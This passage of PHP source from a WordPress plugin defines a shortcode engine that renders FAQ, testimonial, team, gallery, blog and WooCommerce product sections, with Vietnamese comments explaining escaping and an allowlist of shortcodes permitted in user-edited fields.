<?php
namespace WPDS;

if ( ! defined( 'ABSPATH' ) ) {
	exit;
}

/**
 * Dang ky trung tam TAT CA shortcode cua HTML Deploy Studio — Render_Compiler::render_dynamic_section()
 * chi in ra 1 loi goi do_shortcode('[tag ...]') duy nhat cho MOI section duoc chon chuyen sang
 * dong (xem Deploy_Options::OPTION_TO_SHORTCODE), khong bao gio goi truc tiep cac ham render_*
 * duoi day — giu dung nguyen tac "Shortcode Engine": moi shortcode la 1 don vi doc lap, dang ky
 * tap trung, co the dung lai o BAT KY dau (khong chi trang vua deploy).
 *
 * 5 shortcode repeater-backed (faq/testimonials/team/gallery/cta) CHI doc lai dung 1 postmeta
 * "{section}__items" ma Region_Classifier/Block_Detector/Render_Compiler da chuan bi san — KHONG
 * co logic trich xuat/luu du lieu rieng nao o day. blog/woocommerce truy van du lieu SONG
 * (WP_Query/wc_get_products). contact/newsletter la form nhap (submit qua Form_Handler/
 * Newsletter_Store, xem includes/class-form-handler.php + includes/class-newsletter-store.php).
 * map chi la 1 embed tinh theo dia chi da cau hinh.
 */
class Shortcode_Engine {

	/**
	 * Cac shortcode duoc phep CHAY khi nam trong gia tri 1 field richtext do nguoi dung nhap
	 * (xem wpds_render_rich() trong includes/render/wpds-render-functions.php).
	 *
	 * Vi sao phai la DANH SACH TRANG, khong phai do_shortcode() tran:
	 * quyen sua noi dung trang la current_user_can('edit_page') — mot Editor/Author. Cho
	 * do_shortcode() chay tu do tren gia tri ho nhap tuc la cho ho chay MOI shortcode cua MOI
	 * plugin dang cai tren site (form builder, khoi noi dung chi danh cho thanh vien, shortcode
	 * xuat du lieu...). Do la mot buoc leo thang dac quyen, khong phai mot tien ich soan thao.
	 *
	 * KHONG co trong danh sach, va ly do:
	 *  - wpds_faq / wpds_testimonials / wpds_team / wpds_gallery / wpds_cta / wpds_map: chung doc
	 *    post-meta repeater "{section}__items" (hoac "__map_address") CUA CHINH TRANG DANG XEM, nen
	 *    chen vao mot trang khong co du lieu do se ra RONG TRON — de nguoi dung chen roi ngoi doan
	 *    xem minh lam sai o dau thi te hon la khong cho chen.
	 */
	const WHITELIST_IN_FIELD = array(
		'wpds_blog',
		'wpds_woocommerce',
		'wpds_contact',
		'wpds_newsletter',
		'wpds_logo',
		'wpds_menu',
		'wpds_search',
		'wpds_cart',
	);

	/**
	 * Danh muc "khoi chen duoc" cho nut "＋ Khối" trong Trinh sua truc quan — nhan tieng Viet +
	 * doan shortcode se duoc chen. Tra ra qua REST (Field_REST_Controller) chu KHONG hardcode ben
	 * JS, de danh sach hien ra luon khop 1-1 voi WHITELIST_IN_FIELD o tren (2 ban sao la sau nay
	 * them 1 khoi o day roi quen ben kia, nguoi dung chen xong thay in ra chu tho).
	 *
	 * [wpds_contact] CO Y khong kem tham so recipient: gia tri do phai do site ky (xem
	 * Form_Handler::recipient_signature()), phat 1 chuoi mau co recipient la day nguoi dung vao
	 * dung cai bay do.
	 */
	public static function insertable_blocks() {
		$blocks = array(
			array( 'tag' => 'wpds_blog', 'label' => 'Danh sách bài viết', 'shortcode' => '[wpds_blog count="6"]' ),
			array( 'tag' => 'wpds_woocommerce', 'label' => 'Danh sách sản phẩm', 'shortcode' => '[wpds_woocommerce per_page="8"]' ),
			array( 'tag' => 'wpds_contact', 'label' => 'Form liên hệ', 'shortcode' => '[wpds_contact]' ),
			array( 'tag' => 'wpds_newsletter', 'label' => 'Đăng ký nhận tin', 'shortcode' => '[wpds_newsletter]' ),
			array( 'tag' => 'wpds_menu', 'label' => 'Menu chính', 'shortcode' => '[wpds_menu]' ),
			array( 'tag' => 'wpds_logo', 'label' => 'Logo / tên site', 'shortcode' => '[wpds_logo]' ),
			array( 'tag' => 'wpds_search', 'label' => 'Ô tìm kiếm', 'shortcode' => '[wpds_search]' ),
			array( 'tag' => 'wpds_cart', 'label' => 'Giỏ hàng', 'shortcode' => '[wpds_cart]' ),
		);

		return $blocks;
	}

	public static function init() {
		add_shortcode( 'wpds_faq', array( __CLASS__, 'render_faq' ) );
		add_shortcode( 'wpds_testimonials', array( __CLASS__, 'render_testimonials' ) );
		add_shortcode( 'wpds_team', array( __CLASS__, 'render_team' ) );
		add_shortcode( 'wpds_gallery', array( __CLASS__, 'render_gallery' ) );
		add_shortcode( 'wpds_cta', array( __CLASS__, 'render_cta' ) );
		add_shortcode( 'wpds_blog', array( __CLASS__, 'render_blog' ) );
		add_shortcode( 'wpds_woocommerce', array( __CLASS__, 'render_woocommerce' ) );
		add_shortcode( 'wpds_contact', array( __CLASS__, 'render_contact' ) );
		add_shortcode( 'wpds_newsletter', array( __CLASS__, 'render_newsletter' ) );
		add_shortcode( 'wpds_map', array( __CLASS__, 'render_map' ) );
		// 4 "manh ghep" nho dung cho nut "＋ Khối" cua Trinh sua truc quan (xem insertable_blocks()).
		add_shortcode( 'wpds_logo', array( __CLASS__, 'render_logo' ) );
		add_shortcode( 'wpds_menu', array( __CLASS__, 'render_menu' ) );
		add_shortcode( 'wpds_search', array( __CLASS__, 'render_search' ) );
		add_shortcode( 'wpds_cart', array( __CLASS__, 'render_cart' ) );
	}

	/** Doc lai repeater "{section}__items" cua DUNG trang dang xem (get_the_ID()) — dung chung boi 5 shortcode repeater-backed duoi day. */
	private static function items( $section ) {
		$section = sanitize_key( $section );
		if ( $section === '' ) {
			return array();
		}
		return (array) wpds_get_field( get_the_ID(), $section . '__items', array() );
	}

	private static function heading_html( $heading ) {
		$heading = trim( (string) $heading );
		return $heading !== '' ? '<h2 class="wpds-sc-heading">' . esc_html( $heading ) . '</h2>' : '';
	}

	public static function render_faq( $atts ) {
		$atts = shortcode_atts( array( 'section' => '', 'heading' => '' ), $atts, 'wpds_faq' );
		$rows = self::items( $atts['section'] );
		if ( empty( $rows ) ) {
			return '';
		}
		ob_start();
		?>
		<div class="wpds-sc wpds-sc-faq">
			<?php echo wp_kses_post( self::heading_html( $atts['heading'] ) ); ?>
			<?php foreach ( $rows as $row ) : ?>
				<details class="wpds-faq-item">
					<summary><?php echo esc_html( isset( $row['question'] ) ? $row['question'] : '' ); ?></summary>
					<div class="wpds-faq-answer"><?php echo wp_kses_post( isset( $row['answer'] ) ? $row['answer'] : '' ); ?></div>
				</details>
			<?php endforeach; ?>
		</div>
		<?php
		return ob_get_clean();
	}

	public static function render_testimonials( $atts ) {
		$atts = shortcode_atts( array( 'section' => '', 'heading' => '' ), $atts, 'wpds_testimonials' );
		$rows = self::items( $atts['section'] );
		if ( empty( $rows ) ) {
			return '';
		}
		ob_start();
		?>
		<div class="wpds-sc wpds-sc-testimonials">
			<?php echo wp_kses_post( self::heading_html( $atts['heading'] ) ); ?>
			<div class="wpds-sc-grid">
				<?php foreach ( $rows as $row ) : ?>
					<figure class="wpds-testimonial-item">
						<blockquote><?php echo wp_kses_post( isset( $row['quote'] ) ? $row['quote'] : '' ); ?></blockquote>
						<figcaption>
							<?php if ( ! empty( $row['avatar'] ) ) : ?><img src="<?php echo esc_url( $row['avatar'] ); ?>" alt="" class="wpds-testimonial-avatar"><?php endif; ?>
							<?php echo esc_html( isset( $row['name'] ) ? $row['name'] : '' ); ?>
						</figcaption>
					</figure>
				<?php endforeach; ?>
			</div>
		</div>
		<?php
		return ob_get_clean();
	}

	public static function render_team( $atts ) {
		$atts = shortcode_atts( array( 'section' => '', 'heading' => '' ), $atts, 'wpds_team' );
		$rows = self::items( $atts['section'] );
		if ( empty( $rows ) ) {
			return '';
		}
		ob_start();
		?>
		<div class="wpds-sc wpds-sc-team">
			<?php echo wp_kses_post( self::heading_html( $atts['heading'] ) ); ?>
			<div class="wpds-sc-grid">
				<?php foreach ( $rows as $row ) : ?>
					<div class="wpds-team-item">
						<?php if ( ! empty( $row['photo'] ) ) : ?><img src="<?php echo esc_url( $row['photo'] ); ?>" alt="" class="wpds-team-photo"><?php endif; ?>
						<h3><?php echo esc_html( isset( $row['name'] ) ? $row['name'] : '' ); ?></h3>
						<?php if ( ! empty( $row['role'] ) ) : ?><p class="wpds-team-role"><?php echo esc_html( $row['role'] ); ?></p><?php endif; ?>
					</div>
				<?php endforeach; ?>
			</div>
		</div>
		<?php
		return ob_get_clean();
	}

	/** v1 don gian hoa (nhu PLAN da ghi ro): xem anh full-size qua link mo tab moi, KHONG co JS lightbox. */
	public static function render_gallery( $atts ) {
		$atts = shortcode_atts( array( 'section' => '', 'heading' => '' ), $atts, 'wpds_gallery' );
		$rows = self::items( $atts['section'] );
		if ( empty( $rows ) ) {
			return '';
		}
		ob_start();
		?>
		<div class="wpds-sc wpds-sc-gallery">
			<?php echo wp_kses_post( self::heading_html( $atts['heading'] ) ); ?>
			<div class="wpds-sc-grid wpds-gallery-grid">
				<?php foreach ( $rows as $row ) :
					if ( empty( $row['image'] ) ) {
						continue;
					}
					?>
					<figure class="wpds-gallery-item">
						<a href="<?php echo esc_url( $row['image'] ); ?>" target="_blank" rel="noopener">
							<img src="<?php echo esc_url( $row['image'] ); ?>" alt="<?php echo esc_attr( isset( $row['caption'] ) ? $row['caption'] : '' ); ?>">
						</a>
						<?php if ( ! empty( $row['caption'] ) ) : ?><figcaption><?php echo esc_html( $row['caption'] ); ?></figcaption><?php endif; ?>
					</figure>
				<?php endforeach; ?>
			</div>
		</div>
		<?php
		return ob_get_clean();
	}

	public static function render_cta( $atts ) {
		$atts = shortcode_atts( array( 'section' => '', 'heading' => '' ), $atts, 'wpds_cta' );
		$rows = self::items( $atts['section'] );
		if ( empty( $rows ) ) {
			return '';
		}
		ob_start();
		?>
		<div class="wpds-sc wpds-sc-cta">
			<?php foreach ( $rows as $row ) : ?>
				<div class="wpds-cta-banner">
					<?php if ( ! empty( $row['image'] ) ) : ?><img src="<?php echo esc_url( $row['image'] ); ?>" alt="" class="wpds-cta-image"><?php endif; ?>
					<div class="wpds-cta-body">
						<?php if ( ! empty( $row['heading'] ) ) : ?><h3><?php echo esc_html( $row['heading'] ); ?></h3><?php endif; ?>
						<?php if ( ! empty( $row['text'] ) ) : ?><div class="wpds-cta-text"><?php echo wp_kses_post( $row['text'] ); ?></div><?php endif; ?>
						<?php if ( ! empty( $row['button_url'] ) ) : ?><a class="wpds-cta-btn" href="<?php echo esc_url( $row['button_url'] ); ?>">Tìm hiểu thêm</a><?php endif; ?>
					</div>
				</div>
			<?php endforeach; ?>
		</div>
		<?php
		return ob_get_clean();
	}

	public static function render_blog( $atts ) {
		// Default lay tu Layouts_Options (man hinh "Layouts", cau hinh SITE-WIDE) — [wpds_blog]
		// khong kem thuoc tinh nao se doc dung gia tri do; shortcode_atts() CHI roi ve default khi
		// 1 key VANG MAT hoan toan trong $atts, khong phai khi no la chuoi rong "" — nen loi goi
		// TU DONG cua Render_Compiler::render_dynamic_section() (luon dien du moi thuoc tinh tu
		// deploy_option_config) khong bao gio bi anh huong boi thay doi nay.
		$atts = shortcode_atts( Layouts_Options::blog_listing_defaults(), $atts, 'wpds_blog' );
		return self::render_blog_from_atts( $atts, 0 );
	}

	/**
	 * @return int So phut doc uoc tinh (~200 tu/phut, toi thieu 1) — dung chung boi normalize_post()
	 * (the blog danh sach/lien quan) VA includes/render/blog-detail/_meta.php (dong meta tren chinh
	 * trang chi tiet, theo yeu cau truc tiep "thêm chức năng thời gian đọc bao nhiêu phút") — 1 thuat
	 * toan DUY NHAT, tranh 2 noi tinh lech nhau. preg_split theo khoang trang (KHONG dung
	 * str_word_count — ham do chi nhan dien ky tu ASCII, dem sai/thieu voi tieng Viet co dau).
	 */
	public static function read_time_minutes( \WP_Post $post ) {
		$word_count = count( array_filter( preg_split( '/\s+/u', trim( wp_strip_all_tags( $post->post_content ) ) ) ) );
		return max( 1, (int) ceil( $word_count / 200 ) );
	}

	/** @return array Shape dung chung boi normalize_post()/du lieu bai viet — tieu thu boi render_blog_card(). */
	private static function normalize_post( \WP_Post $post ) {
		$categories = get_the_category( $post->ID );
		$cat_name   = ! empty( $categories ) ? $categories[0]->name : '';
		$excerpt    = ( post_password_required( $post ) || has_excerpt( $post ) ) ? get_the_excerpt( $post ) : wp_strip_all_tags( $post->post_content );
		return array(
			'id'         => $post->ID,
			'permalink'  => get_permalink( $post ),
			'title'      => get_the_title( $post ),
			'excerpt'    => wp_trim_words( $excerpt, 24 ),
			'image_html' => has_post_thumbnail( $post ) ? get_the_post_thumbnail( $post, 'medium' ) : '',
			'date'       => get_the_date( '', $post ),
			'author'     => get_the_author_meta( 'display_name', $post->post_author ),
			'category'   => $cat_name,
			'read_time'  => self::read_time_minutes( $post ),
		);
	}

	/**
	 * Wrapper CONG KHAI cho normalize_post() (goc private) — cho phep noi khac trong plugin (vd
	 * includes/render/blog-detail/_related.php, khoi "Bài viết liên quan") tai su dung DUNG 1 lop
	 * chuan hoa + render_blog_card() thay vi tu viet lai markup the rieng, giu the "Bài viết liên
	 * quan" LUON dong bo giao dien voi the trong [wpds_blog] danh sach (sua 1 cho o render_blog_card()
	 * la ap dung ca 2 noi).
	 */
	public static function post_to_card_item( \WP_Post $post ) {
		return self::normalize_post( $post );
	}

	/**
	 * 2 truy van DUNG CHUNG boi ca includes/render/blog-detail/_related.php (v1/v2/v5, the day du qua
	 * render_blog_card()) LAN _sidebar-related.php (v3/v4, danh sach gon co thumbnail nho — xem file
	 * do) — theo yeu cau truc tiep "Bài viết liên quan đổi thành bài viết mới nhất, thêm nữa là bài
	 * viết nổi bật": tach lam 2 khoi RIENG BIET thay vi 1 khoi "liên quan" nhu truoc (truoc gio thuc
	 * chat CHI la bai moi nhat, khong loc theo danh muc/tag lien quan gi ca — doi ten cho DUNG BAN
	 * CHAT thay vi sua thuat toan). "Nổi bật" dung tinh nang Sticky Posts CO SAN cua WordPress
	 * (Đăng > Đẩy bài viết này lên đầu) — khong them field/taxonomy rieng nao, tan dung co che
	 * "featured" chuan cua WP ma da so nguoi dung/theme quen thuoc san.
	 */
	public static function query_latest_posts( $exclude_id, $count ) {
		return new \WP_Query( array(
			'post_type'           => 'post',
			'post_status'         => 'publish',
			'posts_per_page'      => $count,
			'post__not_in'        => array( (int) $exclude_id ), // phpcs:ignore WordPressVIPMinimum.Performance.WPQueryParams.PostNotIn_post__not_in -- luon dung DUNG 1 ID (bai hien tai) de loai khoi "Bai viet moi nhat", khong phai danh sach loai tru lon.
			'orderby'             => 'date',
			'order'               => 'DESC',
			'ignore_sticky_posts' => true,
			'no_found_rows'       => true,
		) );
	}

	/** @return \WP_Query|null Null neu khong co bai sticky nao (ngoai chinh bai dang xem) — nguoc lai voi query_latest_posts() luon co WP_Query (co the rong), tra null o day de noi goi khoi phai tu kiem tra get_option('sticky_posts') lai lan nua. */
	public static function query_featured_posts( $exclude_id, $count ) {
		$sticky = array_diff(
			array_map( 'intval', (array) get_option( 'sticky_posts' ) ),
			array( (int) $exclude_id )
		);
		if ( empty( $sticky ) ) {
			return null;
		}
		return new \WP_Query( array(
			'post_type'           => 'post',
			'post_status'         => 'publish',
			'post__in'            => $sticky,
			'posts_per_page'      => $count,
			'orderby'             => 'post__in', // giu dung thu tu $sticky (get_option('sticky_posts') tra ve theo thu tu GHIM GAN NHAT truoc).
			'ignore_sticky_posts' => true,
			'no_found_rows'       => true,
		) );
	}

	/**
	 * Ve 1 the bai viet — DUNG CHUNG boi render_blog_from_atts() (site cong khai) VA Layouts_Preview
	 * (iframe preview trong wp-admin), cung co che voi render_product_card() — 1 ham DUY NHAT, dam
	 * bao preview khong bao gio lech site that. $item da chuan hoa qua normalize_post()/
	 * du lieu bai viet, $display la cac co show_image/date/author/excerpt/readmore/
	 * category/read_time (bool).
	 */
	public static function render_blog_card( array $item, array $display ) {
		ob_start();
		?>
		<article class="wpds-blog-card">
			<?php if ( ! empty( $display['show_image'] ) ) : ?>
				<a href="<?php echo esc_url( $item['permalink'] ); ?>" class="wpds-blog-thumb">
					<?php if ( $item['image_html'] !== '' ) : ?>
						<?php echo wp_kses_post( $item['image_html'] ); ?>
					<?php else : ?>
						<span class="wpds-blog-thumb-placeholder" aria-hidden="true"></span>
					<?php endif; ?>
					<?php if ( ! empty( $display['show_category'] ) && $item['category'] !== '' ) : ?>
						<span class="wpds-blog-card-cat"><?php echo esc_html( $item['category'] ); ?></span>
					<?php endif; ?>
				</a>
			<?php endif; ?>
			<div class="wpds-blog-card-body">
				<?php if ( empty( $display['show_image'] ) && ! empty( $display['show_category'] ) && $item['category'] !== '' ) : ?>
					<span class="wpds-blog-card-cat wpds-blog-card-cat-inline"><?php echo esc_html( $item['category'] ); ?></span>
				<?php endif; ?>
				<h3 class="wpds-blog-title"><a href="<?php echo esc_url( $item['permalink'] ); ?>"><?php echo esc_html( $item['title'] ); ?></a></h3>
				<?php // Meta (ngay/tac gia/thoi gian doc) dat NGAY DUOI tieu de, TRUOC excerpt — theo yeu
				// cau truc tiep (dua len tren thay vi nam giua excerpt va nut "Đọc tiếp"). ?>
				<?php if ( ! empty( $display['show_date'] ) || ! empty( $display['show_author'] ) || ! empty( $display['show_read_time'] ) ) : ?>
					<div class="wpds-blog-meta">
						<?php if ( ! empty( $display['show_date'] ) ) : ?><time><?php echo esc_html( $item['date'] ); ?></time><?php endif; ?>
						<?php if ( ! empty( $display['show_author'] ) ) : ?><span class="wpds-blog-author"><?php echo esc_html( $item['author'] ); ?></span><?php endif; ?>
						<?php if ( ! empty( $display['show_read_time'] ) ) : ?><span class="wpds-blog-readtime"><?php echo (int) $item['read_time']; ?> phút đọc</span><?php endif; ?>
					</div>
				<?php endif; ?>
				<?php if ( ! empty( $display['show_excerpt'] ) && $item['excerpt'] !== '' ) : ?>
					<div class="wpds-blog-excerpt"><?php echo esc_html( $item['excerpt'] ); ?></div>
				<?php endif; ?>
				<?php if ( ! empty( $display['show_readmore'] ) ) : ?>
					<a class="wpds-blog-readmore" href="<?php echo esc_url( $item['permalink'] ); ?>">Đọc tiếp →</a>
				<?php endif; ?>
			</div>
		</article>
		<?php
		return ob_get_clean();
	}

	/**
	 * Phan THAT SU dung chung giua shortcode that (render_blog(), $pinned_post_id=0) VA
	 * Layouts_Preview::render_blog_listing() (preview realtime trong wp-admin, $pinned_post_id co
	 * the >0 khi admin chon 1 bai viet that cu the) — 1 ham DUY NHAT, dam bao preview KHONG BAO GIO
	 * lech voi site that (cung triet ly voi render_woocommerce_from_atts()). $atts o day PHAI DA qua
	 * shortcode_atts()/sanitize (khong goi truc tiep voi du lieu GET tho).
	 */
	public static function render_blog_from_atts( array $atts, $pinned_post_id ) {
		$pinned_post_id = (int) $pinned_post_id;
		$items          = array();

		if ( $pinned_post_id > 0 ) {
			$args = array(
				'post_type'           => 'post',
				'post_status'         => 'publish',
				'p'                   => $pinned_post_id,
				'posts_per_page'      => 1,
				'ignore_sticky_posts' => true,
			);
		} else {
			$args = array(
				'post_type'           => 'post',
				'post_status'         => 'publish',
				'posts_per_page'      => max( 1, min( 24, (int) $atts['count'] ) ),
				'ignore_sticky_posts' => true,
				'orderby'             => Layouts_Options::sanitize_enum_blog_orderby( isset( $atts['orderby'] ) ? $atts['orderby'] : 'date' ),
				'order'               => Layouts_Options::sanitize_enum_asc_desc( isset( $atts['order'] ) ? $atts['order'] : 'DESC' ),
			);
			if ( $atts['category'] !== '' ) {
				$args['category_name'] = sanitize_title( $atts['category'] );
			}
		}
		$q = new \WP_Query( $args );
		if ( $q->have_posts() ) {
			while ( $q->have_posts() ) {
				$q->the_post();
				$items[] = self::normalize_post( get_post() );
			}
			wp_reset_postdata();
		}

		$display = array(
			'show_image'     => Layouts_Options::bool_atom( isset( $atts['show_image'] ) ? $atts['show_image'] : true ),
			'show_date'      => Layouts_Options::bool_atom( isset( $atts['show_date'] ) ? $atts['show_date'] : true ),
			'show_author'    => Layouts_Options::bool_atom( isset( $atts['show_author'] ) ? $atts['show_author'] : true ),
			'show_excerpt'   => Layouts_Options::bool_atom( isset( $atts['show_excerpt'] ) ? $atts['show_excerpt'] : true ),
			'show_readmore'  => Layouts_Options::bool_atom( isset( $atts['show_readmore'] ) ? $atts['show_readmore'] : true ),
			'show_category'  => Layouts_Options::bool_atom( isset( $atts['show_category'] ) ? $atts['show_category'] : true ),
			'show_read_time' => Layouts_Options::bool_atom( isset( $atts['show_read_time'] ) ? $atts['show_read_time'] : false, false ),
		);
		$layout = in_array( $atts['layout'], array( 'grid', 'list', 'masonry' ), true ) ? $atts['layout'] : 'grid';
		// "Số cột" chi thuc su co y nghia o Grid/Masonry (List la 1 cot xep doc) nhung van luon xuat
		// CSS var — .wpds-sc-blog-list khong doc toi 3 bien nay nen vo hai, giong cach --wpds-wc-columns
		// cua render_woocommerce_from_atts() luon duoc gan bat ke type la gi.
		$columns         = Layouts_Options::clamp_columns( isset( $atts['columns'] ) ? $atts['columns'] : 4, 2, 6, 4 );
		$columns_tablet  = Layouts_Options::clamp_columns( isset( $atts['columns_tablet'] ) ? $atts['columns_tablet'] : 2, 1, 4, 2 );
		$columns_mobile  = Layouts_Options::clamp_columns( isset( $atts['columns_mobile'] ) ? $atts['columns_mobile'] : 1, 1, 2, 1 );

		ob_start();
		$wpds_blog_style_css = self::blog_style_override_css_vars( $atts );
		?>
		<div class="wpds-sc wpds-sc-blog wpds-sc-blog-<?php echo esc_attr( $layout ); ?>"<?php if ( $wpds_blog_style_css !== '' ) : ?> style="<?php echo esc_attr( $wpds_blog_style_css ); ?>"<?php endif; ?>>
			<?php echo wp_kses_post( self::heading_html( $atts['heading'] ) ); ?>
			<?php if ( empty( $items ) ) : ?>
				<p class="wpds-sc-empty">Chưa có bài viết nào.</p>
			<?php else : ?>
				<div class="wpds-blog-grid" style="--wpds-blog-columns:<?php echo (int) $columns; ?>;--wpds-blog-columns-tablet:<?php echo (int) $columns_tablet; ?>;--wpds-blog-columns-mobile:<?php echo (int) $columns_mobile; ?>;">
					<?php foreach ( $items as $item ) : ?>
						<?php echo wp_kses( self::render_blog_card( $item, $display ), Html_Allowlist::tags() ); ?>
					<?php endforeach; ?>
				</div>
			<?php endif; ?>
		</div>
		<?php
		return ob_get_clean();
	}

	/**
	 * "Click-to-edit" mau chu tieu de tren preview — tuong duong style_override_css_vars() (WooCommerce,
	 * xem duoi) nhung THU GON CHI 1 muc tieu (tieu de) x 1 thuoc tinh (mau chu), dung dung pham vi yeu
	 * cau truc tiep "thay đổi màu chữ tiêu đề trong Xem trước danh sách... giống như bên sản phẩm" —
	 * KHONG doi ca size/weight/nhieu muc tieu nhu STYLE_TARGETS ben San pham. Khong dung chung
	 * STYLE_TARGETS/style_override_css_vars(): 2 tap muc tieu khac han nhau (San pham: name/price/
	 * rating/badge/addcart, Blog: chi title) — ep dung chung se phai them 4 "muc tieu rong" vo nghia
	 * cho Blog. TU SANITIZE lai o day (khong tin $atts, cung ly do voi style_override_css_vars()) truoc
	 * khi in thang vao thuoc tinh style — khong can esc_attr() rieng vi da ep ve dung dang hex 6 so.
	 */
	private static function blog_style_override_css_vars( array $atts ) {
		$color = isset( $atts['style_title_color'] ) ? trim( (string) $atts['style_title_color'] ) : '';
		return ( $color !== '' && preg_match( '/^#[0-9a-fA-F]{6}$/', $color ) ) ? '--wpds-style-title-color:' . $color . ';' : '';
	}

	/**
	 * Ep 1 WC_Product THAT ve mang CHUAN HOA — CUNG shape voi du lieu san pham, de
	 * render_product_card() ve duoc CA HAI nguon qua CHUNG 1 ham (khong co 2 ban markup lech nhau).
	 * add_to_cart_html: capture qua ob_start() quanh woocommerce_template_loop_add_to_cart() —
	 * ham do BAT BUOC doc $GLOBALS['product'] (khong nhan tham so), nen phai gan tam global nay
	 * roi tra lai gia tri cu ngay sau, giu dung hanh vi AJAX add-to-cart THAT cua WooCommerce.
	 */
	public static function normalize_wc_product( \WC_Product $p ) {
		$regular = $p->get_regular_price();
		$sale    = $p->get_sale_price();
		$sale_percent = 0;
		if ( $regular !== '' && $sale !== '' && (float) $regular > (float) $sale ) {
			// max(0, ...): du lieu san pham co the bi cau hinh sai (sale_price >= regular_price, WC
			// khong ep buoc cung server-side, chi canh bao o UI admin) — khong bao gio hien badge "-N%"
			// am (vd "--50%") tren storefront that.
			$sale_percent = max( 0, (int) round( ( ( (float) $regular - (float) $sale ) / (float) $regular ) * 100 ) );
		}
		$add_to_cart_html = '';
		if ( function_exists( 'woocommerce_template_loop_add_to_cart' ) ) {
			$prev_global = isset( $GLOBALS['product'] ) ? $GLOBALS['product'] : null;
			$GLOBALS['product'] = $p; // phpcs:ignore WordPress.NamingConventions.PrefixAllGlobals.NonPrefixedVariableFound -- "product" la global CUA WooCommerce (cac ham template WC nhu woocommerce_template_loop_add_to_cart() tu doc $GLOBALS['product']), phai giu dung ten, khong duoc doi tien to.
			ob_start();
			woocommerce_template_loop_add_to_cart();
			$add_to_cart_html = ob_get_clean();
			$GLOBALS['product'] = $prev_global; // phpcs:ignore WordPress.NamingConventions.PrefixAllGlobals.NonPrefixedVariableFound -- xem ghi chu tren.
		}
		$created_ts = 0;
		$date_created = $p->get_date_created();
		if ( $date_created ) {
			$created_ts = $date_created->getTimestamp();
		}
		return array(
			'id'               => $p->get_id(),
			'name'             => $p->get_name(),
			'permalink'        => $p->get_permalink(),
			'image_html'       => $p->get_image( 'medium' ),
			'price_html'       => $p->get_price_html(),
			'regular_price'    => $regular,
			'sale_price'       => $sale,
			'sale_percent'     => $sale_percent,
			'rating'           => (float) $p->get_average_rating(),
			'review_count'     => (int) $p->get_review_count(),
			'sku'              => $p->get_sku(),
			'stock_status'     => $p->get_stock_status(),
			'is_new'           => $created_ts > 0 && $created_ts > ( time() - 14 * DAY_IN_SECONDS ),
			'is_featured'      => $p->is_featured(),
			'add_to_cart_html' => $add_to_cart_html,
		);
	}

	private static function stars_html( $rating ) {
		$rating = max( 0, min( 5, (float) $rating ) );
		$full   = (int) round( $rating );
		$html   = '<span class="wpds-wc-stars" aria-hidden="true">';
		for ( $i = 0; $i < 5; $i++ ) {
			$html .= $i < $full ? '★' : '☆';
		}
		return $html . '</span>';
	}

	private static function stock_label( $status ) {
		$map = array( 'instock' => 'Còn hàng', 'outofstock' => 'Hết hàng', 'onbackorder' => 'Đặt trước' );
		return isset( $map[ $status ] ) ? $map[ $status ] : '';
	}

	/**
	 * "Click-to-edit" style override — sinh chuoi CSS custom property (--wpds-style-{target}-size/
	 * -color/-weight) de gan vao style="" cua wrapper .wpds-sc-wc-*; shortcodes.css doc lai qua
	 * var(--wpds-style-X-Y, <mac dinh cu>) tren .wpds-wc-name/-price/-rating/-badge/-addcart
	 * — KHONG can sua render_product_card() vi CSS custom property TU KE THUA xuong moi phan tu con
	 * trong wrapper, dung 1 co che duy nhat cho ca preview lan site that (goi qua CHUNG
	 * render_woocommerce_from_atts()). TU SANITIZE lai o day (khong tin $atts, du da qua
	 * Layouts_Options::sanitize() o duong luu — o day co the la du lieu GO TAY tu 1 o richtext, xem
	 * WHITELIST_IN_FIELD) truoc khi in thang vao thuoc tinh style — khong dung esc_attr() rieng vi
	 * gia tri da bi ep ve dung 1 trong cac dang so nguyen/hex-color/tu khoa co dinh, khong con ky tu
	 * nao can thoat.
	 */
	private static function style_override_css_vars( array $atts ) {
		$css = '';
		foreach ( Layouts_Options::STYLE_TARGETS as $target ) {
			$size = isset( $atts[ 'style_' . $target . '_size' ] ) ? trim( (string) $atts[ 'style_' . $target . '_size' ] ) : '';
			if ( $size !== '' && ctype_digit( $size ) ) {
				$size_int = max( 10, min( 72, (int) $size ) );
				$css     .= '--wpds-style-' . $target . '-size:' . $size_int . 'px;';
			}
			$color = isset( $atts[ 'style_' . $target . '_color' ] ) ? trim( (string) $atts[ 'style_' . $target . '_color' ] ) : '';
			if ( $color !== '' && preg_match( '/^#[0-9a-fA-F]{6}$/', $color ) ) {
				$css .= '--wpds-style-' . $target . '-color:' . $color . ';';
			}
			$weight = isset( $atts[ 'style_' . $target . '_weight' ] ) ? trim( (string) $atts[ 'style_' . $target . '_weight' ] ) : '';
			if ( in_array( $weight, array( 'normal', '600', '700', '800' ), true ) ) {
				$css .= '--wpds-style-' . $target . '-weight:' . $weight . ';';
			}
		}
		return $css;
	}

	/**
	 * Ve 1 the san pham — DUNG CHUNG boi render_woocommerce() (site cong khai) VA Layouts_Preview
	 * (iframe preview trong wp-admin), day la co che DUY NHAT dam bao preview KHONG BAO GIO lech
	 * voi site that: 1 ham, 2 noi goi, khong co ban thu 2. $item o shape chuan hoa (xem
	 * normalize_wc_product()/du lieu san pham), $display la cac co show_rating/price/
	 * addcart/badge/stock (bool).
	 */
	public static function render_product_card( array $item, array $display ) {
		ob_start();
		?>
		<div class="wpds-wc-card">
			<a href="<?php echo esc_url( $item['permalink'] ); ?>" class="wpds-wc-card-media">
				<?php if ( ! empty( $display['show_badge'] ) || ! empty( $display['show_featured'] ) ) : ?>
					<div class="wpds-wc-badges-left">
						<?php if ( ! empty( $display['show_badge'] ) && ! empty( $item['is_new'] ) ) : ?><span class="wpds-wc-badge wpds-wc-badge-new">Mới</span><?php endif; ?>
						<?php if ( ! empty( $display['show_featured'] ) && ! empty( $item['is_featured'] ) ) : ?><span class="wpds-wc-badge wpds-wc-badge-featured">⭐ Nổi bật</span><?php endif; ?>
						<?php if ( ! empty( $display['show_badge'] ) && ! empty( $item['sale_percent'] ) ) : ?><span class="wpds-wc-badge wpds-wc-badge-sale">-<?php echo (int) $item['sale_percent']; ?>%</span><?php endif; ?>
					</div>
				<?php endif; ?>
				<?php echo wp_kses_post( $item['image_html'] ); ?>
			</a>
			<div class="wpds-wc-card-body">
				<h3 class="wpds-wc-name"><a href="<?php echo esc_url( $item['permalink'] ); ?>"><?php echo esc_html( $item['name'] ); ?></a></h3>
				<?php if ( ! empty( $display['show_rating'] ) && ! empty( $item['rating'] ) ) : ?>
